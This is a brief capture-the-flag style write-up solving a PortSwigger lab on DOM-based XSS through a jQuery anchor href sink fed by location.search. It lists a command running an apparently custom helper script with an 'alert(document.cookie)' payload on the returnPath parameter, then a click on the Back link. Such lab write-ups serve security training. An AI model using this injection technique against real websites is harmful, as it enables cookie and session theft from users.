# DOM XSS in jQuery anchor href attribute sink using location.search source

https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-jquery-href-attribute-sink

## Exploit

1. `python -m lib.xss.fire <lab-url> --path /feedback --param returnPath --click '#backLink' --js 'alert(document.cookie)'`
2. Load the printed URL in the lab browser and click the "Back" link.
